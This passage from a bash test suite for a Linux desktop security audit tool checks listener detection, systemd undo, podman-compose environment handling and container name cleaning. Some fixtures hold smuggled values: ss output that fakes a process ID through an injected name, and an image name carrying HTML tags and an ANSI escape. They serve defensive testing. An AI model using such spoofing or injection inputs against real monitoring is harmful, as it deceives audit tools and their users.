        python3 -I -c 'import json,sys; d=json.load(open(sys.argv[1])); assert d["affects"]==[], d["affects"]; assert "8765" in d["commands"] and "3389" not in d["commands"]' "$W/exp5-confirm.json" \
            && [[ "${F_AFFECT[0]}" == $'remote_desktop!|Other devices can no longer reach it.\nsharing~|x' ]] && echo "confirm-affects-only-what-changes"
        # The undo question: HTML in the window (title and commands), as in kdialog.
        ui_app() { printf '%s' "$2" > "$W/exp5-dialog.json"; printf '{"button": 1}'; return 0; }
        ui_choice3 "<h3>Undo: 3 service(s)</h3>$(_pre 'firewall-cmd --zone=Z --remove-rich-rule="x"' 30)" "" "Undo it" "Keep it" "Stop" careful || true
        python3 -I -c 'import json,sys; d=json.load(open(sys.argv[1])); assert d["title"]=="Undo: 3 service(s)", d["title"]; assert "<pre style" in d["html"] and "&lt;pre" not in d["html"] and "<h3>" not in d["html"], d["html"]' "$W/exp5-dialog.json" \
            && echo "undo-question-rich-in-window"
    )

    # Expected keys are compared byte for byte, and a port's key keeps the
    # program's path as it is.
    (
        _csv_has "a?b,c" "a?b" && ! _csv_has "a?b,c" "axb" && ! _csv_has "a*" "ab" && ! _csv_has "[ab]" "a" && echo "expected-keys-literal"
        mkdir -p "$W/exp6/proc/51" "$W/exp6/proc/52"
        ln -sfn "/opt/my app" "$W/exp6/proc/51/exe"; ln -sfn "/opt/my?app" "$W/exp6/proc/52/exe"
        ( AUDIT_ROOT="$W/exp6"
          k1=$(_port_item 8080/tcp 51 x); k2=$(_port_item 8080/tcp 52 x)
          [[ "$k1" == "8080/tcp /opt/my app" && "$k2" == "8080/tcp /opt/my?app" && "$k1" != "$k2" ]] ) && echo "port-key-keeps-the-path"
        # Everything ticked but the Expected list cannot be saved: said, and
        # not counted as done.
        KS6="$W/exp6-state"; rm -rf "$KS6"; mkdir -p "$KS6"; STATE_DIR="$KS6"; KEPT_FILE=""
        ln -s "$W/nowhere" "$KS6/expected"; kept_load
        F_SEV=(medium); F_CHECK=(check_t6); F_TITLE=("t6"); F_STATE=(open); F_KEYX=("a"); CURRENT_FINDING=0
        ui_checklist() { shift; while [[ $# -ge 3 ]]; do echo "$1"; shift 3; done; }
        ui_error() { printf '%s\n' "$1" >> "$W/exp6-err"; }
        : > "$W/exp6-err"
        ! expected_pick todo "t" a a A off && grep -q '^Could not save the Expected list' "$W/exp6-err" && echo "expected-ticks-save-failure-said"
    )

    # Two programs on one port are two listeners; the same program on IPv4
    # and IPv6 is one, on both families ("*").
    (
        _have() { [[ "$1" == ss ]]; }
        mkdir -p "$W/v6o/proc/sys/net/ipv6"; echo 0 > "$W/v6o/proc/sys/net/ipv6/bindv6only"
        AUDIT_ROOT="$W/v6o"
        ss() {
            printf '%s\n' 'tcp   LISTEN 0 511 0.0.0.0:8080 0.0.0.0:* users:(("node",pid=11,fd=20))' \
                'tcp   LISTEN 0 511 [::]:8080 [::]:* users:(("node",pid=11,fd=21))' \
                'tcp   LISTEN 0 5 0.0.0.0:8080 0.0.0.0:* users:(("python3",pid=12,fd=3))'
        }
        mapfile -t L < <(_listeners)
        [[ ${#L[@]} -eq 2 && "${L[*]}" == *$'\tnode\t11'* && "${L[*]}" == *$'\tpython3\t12'* ]] && echo "listeners-two-programs-one-port"
        # One program on two of the PC's own addresses: "*", so a rule for
        # one of them does not make the port look closed. 0.0.0.0 alone
        # stays as it was; 0.0.0.0 and :: together are "*".
        ss() {
            printf '%s\n' 'tcp   LISTEN 0 511 192.168.1.5:8080 0.0.0.0:* users:(("node",pid=11,fd=20))' \
                'tcp   LISTEN 0 511 10.0.0.5:8080 0.0.0.0:* users:(("node",pid=11,fd=21))' \
                'tcp   LISTEN 0 128 0.0.0.0:22 0.0.0.0:* users:(("sshd",pid=13,fd=3))' \
                'tcp   LISTEN 0 128 [::]:22 [::]:* users:(("sshd",pid=13,fd=4))' \
                'tcp   LISTEN 0 5 192.168.1.5:9000 0.0.0.0:* users:(("app",pid=14,fd=3))'
        }
        mapfile -t L < <(_listeners)
        [[ ${#L[@]} -eq 3 && "${L[0]}" == $'tcp\t*\t22\tsshd\t13' && "${L[1]}" == $'tcp\t*\t8080\tnode\t11' \
           && "${L[2]}" == $'tcp\t192.168.1.5\t9000\tapp\t14' ]] && echo "listeners-own-addresses-wildcard"
        # A lone [::] takes IPv4 too unless bindv6only is 1 (unread: as 0);
        # ss's "*" (an IPv6 socket that takes IPv4) is both; 0.0.0.0 alone
        # is IPv4 only; [::1] stays loopback.
        ss() {
            printf '%s\n' 'tcp   LISTEN 0 128 [::]:2222 [::]:* users:(("sshd",pid=13,fd=4))' \
                'tcp   LISTEN 0 50 *:8096 *:* users:(("jellyfin",pid=15,fd=9))' \
                'udp   UNCONN 0 0 [::]:5353 [::]:* users:(("avahi-daemon",pid=16,fd=13))' \
                'udp   UNCONN 0 0 0.0.0.0:5353 0.0.0.0:* users:(("avahi-daemon",pid=16,fd=12))' \
                'tcp   LISTEN 0 5 0.0.0.0:7000 0.0.0.0:* users:(("app",pid=17,fd=3))' \
                'tcp   LISTEN 0 5 [::1]:631 [::]:* users:(("cupsd",pid=18,fd=7))'
        }
        mapfile -t L < <(_listeners lo)
        [[ ${#L[@]} -eq 5 && "${L[0]}" == $'tcp\t::1\t631\tcupsd\t18\tlo' && "${L[1]}" == $'tcp\t*\t2222\tsshd\t13' \
           && "${L[2]}" == $'tcp\t0.0.0.0\t7000\tapp\t17' && "${L[3]}" == $'tcp\t*\t8096\tjellyfin\t15' \
           && "${L[4]}" == $'udp\t*\t5353\tavahi-daemon\t16' ]] && echo "listeners-v6-wildcard-dual-stack"
        rm -f "$W/v6o/proc/sys/net/ipv6/bindv6only"
        mapfile -t L < <(_listeners)
        [[ ${#L[@]} -eq 4 && "${L[0]}" == $'tcp\t*\t2222\tsshd\t13' ]] && echo "listeners-v6-wildcard-unread-dual-stack"
        echo 1 > "$W/v6o/proc/sys/net/ipv6/bindv6only"
        mapfile -t L < <(_listeners)
        [[ ${#L[@]} -eq 4 && "${L[0]}" == $'tcp\t::\t2222\tsshd\t13' && "${L[3]}" == $'udp\t*\t5353\tavahi-daemon\t16' ]] \
            && echo "listeners-v6-wildcard-v6only"
        # What _fwr_load asks the helper: IPv6 bracketed, one item each,
        # every one of them parsed (none "bad").
        _fwr_run() { printf '%s\n' "$1" > "$W/v6o/spec"; }
        _fwr_lan() { printf 'eth0'; }
        _fwr_load
        [[ "$(< "$W/v6o/spec")" == "1:tcp:[::1]:631,2:tcp:[::]:2222,3:tcp:0.0.0.0:7000,4:tcp:*:8096,5:udp:*:5353" ]] \
            && python3 -I -c 'import importlib.util as u,sys; s=u.spec_from_file_location("f",sys.argv[1]); f=u.module_from_spec(s); s.loader.exec_module(f); b=[]; L=f.parse_listeners(sys.argv[2],b); assert not b and [x.addr for x in L]==["::1","::","0.0.0.0","*","*"] and L[1].fams==(6,), (b,[x.addr for x in L])' \
                "$SCRIPT_DIR/lib/fwreach.py" "$(< "$W/v6o/spec")" \
            && echo "fwr-load-spec-v6-bracketed"
    )

    # ---- A listener's name proves nothing.
    # A program picks its own name; ss's text around it is not to be trusted.
    (
        AUDIT_ROOT="$W/v6o"
        ss() {
            printf '%s\n' 'tcp   LISTEN 0 5 0.0.0.0:7001 0.0.0.0:* users:(("sshd",pid=1,",pid=71,fd=3))' \
                'tcp   LISTEN 0 5 0.0.0.0:7002 0.0.0.0:* users:(("",pid=1,fd=3),(",pid=72,fd=3))' \
                'tcp   LISTEN 0 5 0.0.0.0:7003 0.0.0.0:* users:(("a b",pid=73,fd=3),("sshd",pid=1,fd=4))' \
                'tcp   LISTEN 0 5 0.0.0.0:7004 0.0.0.0:*'
        }
        [[ "$(_listeners)" == $'tcp\t0.0.0.0\t7001\t?\t71\ntcp\t0.0.0.0\t7002\t?\t72\ntcp\t0.0.0.0\t7003\ta?b\t73\ntcp\t0.0.0.0\t7004\t?\t' ]] \
            && echo "listener-name-cannot-fake-a-pid"
    )
    # Processes in a made-up /proc. Their programs are real files: root's in
    # /usr, and an account's own.
    (
        IDR="$W/idproc"; IDU=$(mktemp -d /usr/local/lib/bda-smoke-id.XXXXXX); IDH="$W/idhome"; chmod 755 "$IDU"
        mkdir -p "$IDR/proc" "$IDH"; AUDIT_ROOT="$IDR"; USE_SHARING=1; USE_MEDIA=0; DESKTOP_USER=""
        for f in sshd sshd-session kdeconnectd dnsmasq python3.14 docker-proxy; do : > "$IDU/$f"; done
        for f in sshd steam steamwebhelper python3.14 sunshine-2025.924 spotify localsend_app; do : > "$IDH/$f"; done
        chown -R "$U" "$IDH"
        # idproc PID UID PROGRAM CGROUP
        idproc() {
            mkdir -p "$IDR/proc/$1"; printf 'Name:\tx\nUid:\t%s\t%s\t%s\t%s\n' "$2" "$2" "$2" "$2" > "$IDR/proc/$1/status"
            ln -sfn "$3" "$IDR/proc/$1/exe"; printf '0::%s\n' "$4" > "$IDR/proc/$1/cgroup"
        }
        usr="/user.slice/user-1777.slice/user@1777.service/app.slice/x.scope"
        idproc 10 0 "$IDU/sshd" /system.slice/sshd.service
        idproc 11 1777 "$IDH/sshd" "$usr"                      # an account's program named sshd
        idproc 12 1777 "$IDU/sshd" "$usr"                      # the system's, started by an account
        idproc 13 0 "$IDH/sshd" /system.slice/x.service        # root runs an account's file
        idproc 14 0 "$IDU/sshd" "/system.slice/docker-$(printf 'c%.0s' {1..64}).scope"
        idproc 15 0 "$IDU/python3.14" /system.slice/x.service  # root's Python named sshd
        idproc 16 1777 "$IDU/sshd-session" "$usr"
        idproc 17 65534 "$IDU/dnsmasq" /system.slice/libvirtd.service
        idproc 20 1777 "$IDH/steam" "$usr"
        idproc 21 1777 "$IDH/python3.14" "$usr"                # a script or link named steam
        idproc 22 1777 "$IDH/steamwebhelper" "$usr"
        idproc 23 1777 "$IDU/kdeconnectd" "$usr"
        idproc 24 1777 "$IDH/sunshine-2025.924" "$usr"         # what LizardByte's sunshine links to
        idproc 25 1777 "$IDH/spotify" "$usr"
        idproc 26 1777 "$IDH/localsend_app" "$usr"
        idproc 27 0 "$IDU/docker-proxy" /system.slice/docker.service
        kn() { local o rc=0; o=$(_listener_known "$@") || rc=$?; [[ $rc -ne 0 || -n "$o" ]] && printf '%s' "$rc"; }
        # is EXPECTED-STATUS ARGS...
        good=1
        is() { local want="$1" got; shift; got=$(kn "$@"); [[ "$got" == "$want" ]] || { good=0; echo "  (id: $* gave $got, not $want)" >&2; }; }
        is 0 sshd 2222 tcp 10; is 2 sshd 22 tcp 11; is 2 sshd 2222 tcp 12; is 2 sshd 22 tcp 13; is 2 sshd 22 tcp 14
        is 2 sshd 22 tcp 15; is 2 sshd-session 5555 tcp 16; is 0 dnsmasq 53 udp 17
        is 2 systemd 22 tcp 11
        [[ $good -eq 1 ]] && echo "daemon-name-needs-the-system-program"
        # What Steam, KDE Connect, Sunshine, Spotify and LocalSend do on a
        # normal PC stays expected (voice chat and streams on a UDP port the
        # kernel chose too); another port, or another program, does not.
        good=1
        for a in "steam 27036 tcp 20" "steam 27036 udp 20" "steam 27040 tcp 20" "steam 45678 udp 20" "steamwebhelper 40001 udp 22" \
                 "kdeconnectd 1716 tcp 23" "kdeconnectd 1716 udp 23" "kdeconnectd 1739 tcp 23" "sunshine 47989 tcp 24" "sunshine 47990 tcp 24" \
                 "sunshine 48010 tcp 24" "sunshine 47998 udp 24" "spotify 57621 udp 25" "spotify 39999 tcp 25" "localsend_app 53317 tcp 26"; do
            # shellcheck disable=SC2086
            is 0 $a
        done
        is 2 steam 8080 tcp 20; is 2 steam 45678 tcp 20; is 2 steam 27036 tcp 21; is 2 kdeconnectd 4444 tcp 23; is 2 sunshine 3000 tcp 24
        [[ $good -eq 1 && "$(_listener_known steam 27036 tcp 21)" == *"named like Steam, but the program it runs is python3.14" ]] && echo "app-name-needs-its-program-and-ports"
        # A process that has ended says nothing by itself: its usual port
        # stays expected, an unusual one is judged like any other program's.
        good=1
        is 0 sshd 22 tcp 99; is 2 sshd 4444 tcp 99; is 0 steam 27036 tcp 99; is 0 sshd 22 tcp ""
        [[ $good -eq 1 ]] && echo "ended-process-raises-no-alarm"
        # Sunshine's ports follow from its port setting.
        ( DESKTOP_USER="$U"; _sunshine_conf_dir() { echo "$IDH"; }
          printf 'port = 50000\n' > "$IDH/sunshine.conf"; chown "$U" "$IDH/sunshine.conf"; chmod 755 "$IDH"
          good=1; is 0 sunshine 50000 tcp 24; is 0 sunshine 49995 tcp 24; is 2 sunshine 47989 tcp 24; [[ $good -eq 1 ]] && echo "sunshine-own-port-setting" )
        # The check: two programs named sshd and steam are listed as reachable,
        # with what does not fit; the real ones are only noted.
        fwr_fake open
        _listeners() { printf 'tcp\t0.0.0.0\t%s\t%s\t%s\n' 22 sshd 10 4444 sshd 11 27036 steam 20 8080 steam 21 5355 systemd-resolve 21; }
        F_SEV=(); F_TITLE=(); F_DETAIL=(); F_MANUAL=(); F_FIX=(); F_AFFECT=(); F_KEYX=(); CHECK_NOTE=(); _FEATURE_SEEN=(); FINDINGS_FILE=""; CHECK_ERRORS=()
        CURRENT_CHECK=check_listening_services; _run_isolated check_listening_services > /dev/null 2>&1; CURRENT_CHECK=""
        [[ "${F_TITLE[0]:-}" == "3 service(s) can be reached from your network" \
           && "${F_DETAIL[0]}" == *"4444/tcp  sshd (pid 11"*"it is named like the SSH server, but it is not the one that came with the system"* \
           && "${F_DETAIL[0]}" == *"8080/tcp  steam (pid 21"*"but the program it runs is python3.14"* && "${F_DETAIL[0]}" == *"5355/tcp  systemd-resolve (pid 21"* \
           && "${F_DETAIL[0]}" != *"- 22/tcp"* && "${F_DETAIL[0]}" != *"- 27036/tcp"* && "${F_TITLE[*]}" != *LLMNR* \
           && "${CHECK_NOTE[check_listening_services]}" == *"Expected: 22/tcp SSH (see the SSH check), 27036/tcp Steam"* && ${#CHECK_ERRORS[@]} -eq 0 ]] && echo "named-like-a-service-is-listed"
        # Only the real SSH server's port is offered as "SSH logins".
        _fwr_reset; _fwr_load; [[ "$(_ssh_ports)" == 22/tcp ]] && echo "ssh-ports-only-the-real-server"
        # An account's "sshd" on one address does not hide behind the real
        # one on another address of the same port.
        ( eval "$(sed -n '/^_listeners() {/,/^}/p' "$HERE/../checks/network.sh")"
          ss() { printf 'tcp LISTEN 0 5 %s:2222 0.0.0.0:* users:(("sshd",pid=%s,fd=3))\n' 192.168.1.5 10 192.168.1.6 11; }
          F_SEV=(); F_TITLE=(); F_DETAIL=(); F_FIX=(); F_KEYX=(); CHECK_NOTE=(); CHECK_ERRORS=(); _fwr_reset
          CURRENT_CHECK=check_listening_services; _run_isolated check_listening_services > /dev/null 2>&1
          [[ "${F_DETAIL[0]:-}" == *"2222/tcp  sshd (pid 11"* && "${CHECK_NOTE[check_listening_services]:-}" == *"Expected: 2222/tcp SSH"* ]] && echo "same-name-same-port-both-seen" )
        # Sunshine's settings (the account's file, which may be slow) are
        # read once for all its ports, and not for a program that only has
        # the name.
        ( DESKTOP_USER="$U"; _sunshine_conf_dir() { echo "$IDH"; }; _sunshine_conf_get() { echo read >> "$W/sun-reads"; echo 47989; }
          _user_unit_active() { return 1; }; _user_unit_state() { echo disabled; }; _flatpak_installed() { return 1; }; _MEDIA_LOOKED=1
          reads() { : > "$W/sun-reads"; _fwr_reset; CURRENT_CHECK=check_listening_services; _run_isolated check_listening_services > /dev/null 2>&1; grep -c read "$W/sun-reads"; }
          _listeners() { printf 'tcp\t0.0.0.0\t%s\tsunshine\t21\n' 3001 3002 3003; }; n=$(reads)
          _listeners() { printf 'tcp\t0.0.0.0\t%s\tsunshine\t24\n' 47984 47989 47990 48010; }; n+=" $(reads)"
          [[ "$n" == "0 1" ]] && echo "sunshine-settings-read-once" || echo "sunshine settings read: $n" )
        rm -rf "$IDU"
    )
    # A program that only calls itself a container's forwarder.
    (
        AUDIT_ROOT="$W/fwdproc"; mkdir -p "$AUDIT_ROOT/proc/31" "$AUDIT_ROOT/proc/32"; USE_MEDIA=1; _CTR_OUT=()
        ln -sfn /usr/bin/pasta.avx2 "$AUDIT_ROOT/proc/31/exe"; ln -sfn "$W/python3" "$AUDIT_ROOT/proc/32/exe"
        _ctr_media_for_port() { echo jellyfin; }
        [[ "$(_listener_known pasta 8096 tcp 31)" == "Jellyfin media server in a container" ]] \
            && ! _listener_known pasta 8096 tcp 32 > /dev/null && echo "forwarder-name-needs-its-program"
    )
    # Turning units off: undo puts back how each one was when the fix ran,
    # also after a fix that stopped half way. systemctl here keeps each
    # unit's state in a file: "STARTS RUNS".
    (
        UD="$W/unitstate"; mkdir -p "$UD/bin" "$UD/s"; STATE_DIR="$UD/state"; RUN_ID=u; CURRENT_FINDING=0
        cat > "$UD/bin/systemctl" << CTL
#!/bin/bash
d="$UD/s"; rt=""; now=0; a=()
[[ "\$1" == --user ]] && shift 3
CTL
        cat >> "$UD/bin/systemctl" << 'CTL'
v="$1"; shift
for x in "$@"; do case "$x" in --runtime) rt=-runtime ;; --now) now=1 ;; --*) ;; *) a+=("$x") ;; esac; done
echo "$v$rt ${a[*]}" >> "$d/calls"
[[ "${CTL_FAIL:-}" == "$v ${a[0]}" ]] && exit 1
for u in "${a[@]}"; do
    [[ -f "$d/$u" ]] || exit 1
    read -r s r < "$d/$u"
    case "$v" in
        is-enabled) echo "$s"; [[ "$s" == enabled* || "$s" == static ]]; exit ;;
        is-active) echo "$r"; [[ "$r" == active ]]; exit ;;
        enable) [[ "$s" == masked ]] && exit 1; s="enabled$rt"; [[ $now == 1 ]] && r=active ;;
        disable) [[ "$s" == enabled* ]] && s=disabled; [[ $now == 1 ]] && r=inactive ;;
        mask) s="masked$rt" ;; unmask) s=disabled ;;
        start) [[ "$s" == masked* ]] && exit 1; r=active ;; stop) r=inactive ;;
    esac
    echo "$s $r" > "$d/$u"
done
CTL
        chmod 755 "$UD/bin/systemctl"; export PATH="$UD/bin:$PATH"
        apply_change() { printf '%s\n' "$1" > "$UD/fix"; printf '%s\n' "$2" > "$UD/undo"; }
        # units FAIL A B — fix and undo with sshd.service in state A and
        # sshd.socket in B; prints the state after the fix, then after undo.
        units() {
            echo "$2" > "$UD/s/sshd.service"; echo "$3" > "$UD/s/sshd.socket"
            fix_disable_units sshd.service sshd.socket
            CTL_FAIL="$1" bash -c "set -euo pipefail"$'\n'"$(< "$UD/fix")" > /dev/null 2>&1
            paste -sd, "$UD/s/sshd.service" "$UD/s/sshd.socket" | paste -sd'|'
            bash -c "${_UNDO_TRAP}"$'\n'"$(< "$UD/undo")" > /dev/null 2>&1 || echo "undo failed"
            [[ "$(< "$UD/s/sshd.service")" == "$2" && "$(< "$UD/s/sshd.socket")" == "$3" ]] && echo same
        }
        good=1
        for st in "enabled active|disabled inactive" "disabled active|disabled inactive" "enabled inactive|disabled active" \
                  "enabled-runtime active|enabled inactive" "masked active|static active" "disabled inactive|masked-runtime active"; do
            o=$(units "" "${st%|*}" "${st#*|}")
            [[ "$o" == *$'\nsame' && "${o%%$'\n'*}" != *" active"* && "${o%%$'\n'*}" != *enabled* ]] || { good=0; echo "  (units: $st gave $o)" >&2; }
        done
        [[ $good -eq 1 ]] && echo "units-off-undo-restores-each-state"
        # Stopped half way: before anything was changed, and after the first.
        good=1
        for f in "is-active sshd.socket" "disable sshd.socket" "stop sshd.service"; do
            o=$(units "$f" "enabled active" "enabled inactive"); [[ "$o" == *$'\nsame' ]] || { good=0; echo "  (units: $f gave $o)" >&2; }
        done
        # An account's own services the same way.
        echo "disabled active" > "$UD/s/sunshine.service"; fix_user_units_off "$U" sunshine.service
        bash -c "set -euo pipefail"$'\n'"$(< "$UD/fix")" > /dev/null 2>&1; o=$(< "$UD/s/sunshine.service"); bash -c "$(< "$UD/undo")" > /dev/null 2>&1
        [[ $good -eq 1 && "$o" == "disabled inactive" && "$(< "$UD/s/sunshine.service")" == "disabled active" ]] && echo "units-off-undo-after-half-a-fix"
    )
    # podman-compose gets the compose files' owner as HOME (they may say
    # ${HOME}), but every podman it starts gets root's: root's podman takes
    # programs to run from containers.conf in its HOME. In the fix, its test
    # of the compose program, and the undo.
    (
        PD="$W/pchome"; mkdir -p "$PD/bin"; STATE_DIR="$PD/state"; mkdir -p "$STATE_DIR"; RUN_ID=p; CURRENT_FINDING=0; CHANGE_WARN=()
        printf 'services:\n  web:\n    ports:\n      - 8080:80\n' > "$PD/compose.yml"; chown -R "$U" "$PD/compose.yml"
        # Stand-ins: podman-compose hands its environment on, as the real one.
        cat > "$PD/bin/podman-compose" << 'PC'
#!/bin/bash
p=podman; [[ "$1" == --podman-path ]] && p="$2"
echo "compose HOME=$HOME USER=${USER:-}" >> "$PC_LOG"
PODMAN_CONNECTIONS_CONF=/planted "$p" from-compose
PC
        printf '#!/bin/bash\n[[ "$*" != from-compose ]] || echo "podman HOME=$HOME XDG=${XDG_CONFIG_HOME:-} CONN=${PODMAN_CONNECTIONS_CONF:-}" >> "$PC_LOG"\ncase "$*" in *.Id*) echo cid ;; *Running*) echo true ;; esac\n' > "$PD/bin/podman"
        chmod 755 "$PD/bin/"*; export PATH="$PD/bin:$PATH" PC_LOG="$PD/log" XDG_CONFIG_HOME="$UH/.config"
        _compose_cmd() { echo "$PD/bin/podman-compose"; }
        _ctr_fixable() { local IFS=$'\x1f'; local -a f=(compose "$U" "$PD" proj web "$PD/compose.yml" 8080 "" web cid "$PD/compose.yml"); printf '%s\n' "${f[*]}"; }
        ui_checklist() { return 0; }
        apply_change() { printf '%s\n' "${1//\/usr\/bin\/podman/$PD/bin/podman}" > "$PD/fix"; printf '%s\n' "${2//\/usr\/bin\/podman/$PD/bin/podman}" > "$PD/undo"; }
        fix_containers_localhost 0 "podman|web"
        good=1
        for f in fix undo; do
            : > "$PD/log"; bash -c "set -uo pipefail"$'\n'"$(< "$PD/$f")" > "$PD/out" 2>&1 || good=0
            grep -qx "compose HOME=$UH USER=$U" "$PD/log" && grep -q '^podman HOME=' "$PD/log" \
                && [[ "$(grep '^podman ' "$PD/log" | sort -u)" == 'podman HOME=/root XDG= CONN=' ]] || good=0
        done
        grep -q -- "- 8080:80" "$PD/compose.yml" && [[ $good -eq 1 ]] && echo "root-podman-never-reads-the-owners-home"
    )
    # What an account can hold up (a pipe in a file's place, a program that
    # never answers) ends in time and is said, never taken for "all is well".
    (
        TD="$W/late"; mkdir -p "$TD"; chown "$U" "$TD"; DESKTOP_USER="$U"; USE_STREAMING=1; FINDINGS_FILE=""; F_SEV=(); F_TITLE=(); CHECK_NOTE=(); CHECK_SKIPPED=(); CHECK_ERRORS=()
        runuser -u "$U" -- mkfifo "$TD/sunshine.conf" "$TD/sunshine_state.json"
        _sunshine_installed() { return 0; }; _user_unit_state() { echo enabled; }; _user_unit_active() { return 0; }; _reachable() { return 1; }
        _sunshine_conf_dir() { echo "$TD"; }
        CURRENT_CHECK=check_game_streaming; t0=$SECONDS; _run_isolated check_game_streaming > /dev/null 2>&1
        [[ $((SECONDS - t0)) -lt 30 && "${CHECK_SKIPPED[check_game_streaming]:-}" == *"Sunshine's settings"*"admin login"* && ${#F_TITLE[@]} -eq 0 && ${#CHECK_ERRORS[@]} -eq 0 \
           && "${CHECK_NOTE[check_game_streaming]}" != *"(default)"* ]] && echo "sunshine-settings-not-read-is-said"
        _sunshine_installed() { return 2; }; CHECK_SKIPPED=(); check_game_streaming > /dev/null 2>&1
        [[ "${CHECK_SKIPPED[check_game_streaming]:-}" == *"not known whether Sunshine is installed"* ]] && echo "sunshine-unknown-is-not-absent"
        _ctr_check_runs() { return 0; }; _ctr_ps_load() { _CTR_OUT=(); _CTR_LATE=("root's Podman"); }
        CURRENT_CHECK=check_containers; _run_isolated check_containers > /dev/null 2>&1
        [[ "${CHECK_SKIPPED[check_containers]:-}" == *"the containers of root's Podman"* && ${#CHECK_ERRORS[@]} -eq 0 ]] && echo "containers-list-late-is-said"
        runuser -u "$U" -- mkfifo "$TD/compose.yml"
        _ctr_plan() { printf 'compose\x1f%s\x1f%s\x1fp\x1fs\x1f%s\x1f80\x1f\x1fc\x1fid\n' "$U" "$TD" "$TD/compose.yml"; }; _compose_cmd() { echo x; }
        _user_out_real=$(declare -f _user_out); eval "${_user_out_real/_user_out/_user_out_full}"; _user_out() { shift; _user_out_full 2 "$@"; }
        [[ "$( { _ctr_fixable podman c > /dev/null; } 2>&1 )" == *"could not be read in time"* ]] && echo "compose-file-pipe-ends-in-time"
    )
    # ---- end of the listener, undo and compose tests

    # Container image names come from the user's own store: only plain
    # characters, at most 120 of them, reach root's dialogs and reports.
    (
        cp "$STUB/docker" "$W/docker.bak"
        stub docker << 'DOCKER'
#!/bin/bash
[[ "$1" == "ps" ]] && printf 'running %s\n' $'evil<b>x</b>\e[31m:latest' docker.io/jellyfin/jellyfin:latest "$(printf 'a%.0s' {1..200})" 'docker.io/x/navidrome:1 abcdef0123456789' 'x y 12345'
exit 0
DOCKER
        _have() { [[ "$1" == docker ]]; }; _unit_active() { [[ "$1" == docker.service ]]; }; DESKTOP_USER=""
        out=$(_ctr_images)
        cp "$W/docker.bak" "$STUB/docker"
        mapfile -t L <<< "$out"
        [[ ${#L[@]} -eq 5 && "$out" == *"evil_b_x_/b___31m:latest"* && "$out" == *"docker.io/jellyfin/jellyfin:latest"$'\n'* && "$out" != *$'\e'* ]] \
            && [[ "$out" == *$'docker.io/x/navidrome:1\tabcdef0123456789'* && "$out" == *"x_y_12345"* ]] \
            && ! grep -q '.\{121\}' <<< "$out" && echo "container-image-names-cleaned"
    )
    # The host ports each container publishes are read with it (the host
    # side of each mapping, once), and become the media server's "cport:";
    # those published on a loopback address only (127.0.0.1, ::1) are its
    # "clo:" instead, and one "inspect" per engine tells which container
    # uses the host's network ("cnet:").
    (
        cp "$STUB/docker" "$W/docker.bak"
        stub docker << 'DOCKER'
#!/bin/bash
[[ "$1" == "ps" && "$*" == *" @@{{.Ports}}" ]] && printf 'running %s\n' 'docker.io/jellyfin/jellyfin:latest 0123456789ab @@0.0.0.0:9000->8096/tcp, [::]:9000->8096/tcp, 7359/udp, 0.0.0.0:7400-7401->7359-7360/udp, 127.0.0.1:8920->8920/tcp, [::1]:8930->8930/tcp, 127.0.0.1:9000->8096/tcp' 'docker.io/deluan/navidrome:1 abcdefabcdef @@'
[[ "$1" == inspect && "$*" == *" 0123456789ab abcdefabcdef" ]] && printf '%s\n' '0123456789ab0000000000000000000000000000000000000000000000000000 bridge' 'abcdefabcdef0000000000000000000000000000000000000000000000000000 host'
exit 0
DOCKER
        _have() { [[ "$1" == docker ]]; }; _unit_active() { [[ "$1" == docker.service ]]; }; DESKTOP_USER=""
        _unit_state() { echo disabled; }; _flatpak_installed() { return 1; }
        eval "$(sed -n '/^_media_servers() {/,/^}/p' "$HERE/../lib/wizard.sh")"
        out=$(_ctr_images); _MEDIA_LOOKED=0; ms=$(_media_servers)
        cp "$W/docker.bak" "$STUB/docker"
        [[ "$out" == $'docker.io/deluan/navidrome:1\tabcdefabcdef\t-\thost\t-\ndocker.io/jellyfin/jellyfin:latest\t0123456789ab\t9000/tcp 7400-7401/udp\t-\t8920/tcp 8930/tcp' \
           && "$(cut -f3 <<< "$ms")" == $'ctr cid:abcdefabcdef cport:abcdefabcdef:- cnet:abcdefabcdef:host\nctr cid:0123456789ab cport:0123456789ab:9000/tcp,7400-7401/udp clo:0123456789ab:8920/tcp,8930/tcp' ]] \
            && echo "container-published-ports-read"
    )

    # Saved answers from before the media use: a media server found does
    # not turn it on by itself; the wizard offers it ticked.
    (
        MS="$W/media-state2"; rm -rf "$MS"; mkdir -p "$MS"; STATE_DIR="$MS"; _SET_USE=0; MEDIA_UNASKED=0
        printf 'USE_GAMING=1\nUSE_STREAMING=0\nUSE_DEV=0\nUSE_SSH=0\nUSE_SHARING=0\nUSE_PORTABLE=0\nDEEP=0\nFIX_MODE=confirm\nREPORT_DIR=/r\n' > "$MS/profile.conf"
        DETECTED=(["media"]="Jellyfin is installed (Flatpak)"); USE_MEDIA=1
        load_profile
        [[ "$USE_MEDIA" == 0 && "$MEDIA_UNASKED" == 1 && "$(_usecase_summary)" != *media* ]] && _media_preselect \
            && OS_PRETTY="Bazzite" CHASSIS=desktop DISK_ENCRYPTED=yes \
            && python3 -I -c 'import json,sys; d=json.loads(sys.argv[1]); assert "media" in d["answers"]["use"], d' "$(_wizard_input)" \
            && save_profile && [[ "$MEDIA_UNASKED" == 0 ]] && grep -qx 'USE_MEDIA=0' "$MS/profile.conf" && ! _media_preselect \
            && echo "media-use-not-turned-on-by-upgrade"
    )

    # Expected item keys: "%", commas, brackets and control characters are
    # written as %XX, so different items never share a key and a 0x1f byte
    # can be saved; items an earlier version wrote (";" for ",") carry over.
    (
        log() { :; }
        k1=$(_item_key "a,b"); k2=$(_item_key "a;b"); k3=$(_item_key "x[1]"); k4=$(_item_key "x(1)"); k5=$(_item_key $'bad\x1fname\tx'); k6=$(_item_key "50%")
        [[ "$k1" == "a%2Cb" && "$k1" != "$k2" && "$k3" == "x%5B1%5D" && "$k3" != "$k4" && "$k5" == "bad%1Fname%09x" && "$k6" == "50%25" \
           && "$(_item_text "$k1")" == "a,b" && "$(_item_text "$k6")" == "50%" && "$(_item_key "8080/tcp /opt/my app")" == "8080/tcp /opt/my app" \
           && "$(_item_key_old "$k1")" == "a;b" && "$(_item_key_old "$k3")" == "x(1)" && "$(_items_text "$k1,$k3")" == "a,b, x[1]" ]] \
            && echo "item-keys-percent-encoded"
        # Byte by byte, whatever the locale: a UTF-8 name keeps its letters
        # (U+0085 is not a control character there) and comes back the same.
        n=$'caf\xc3\xa9 \xc2\x85x,1'
        ka=$(LC_ALL=C.UTF-8 _item_key "$n"); kb=$(LC_ALL=C _item_key "$n")
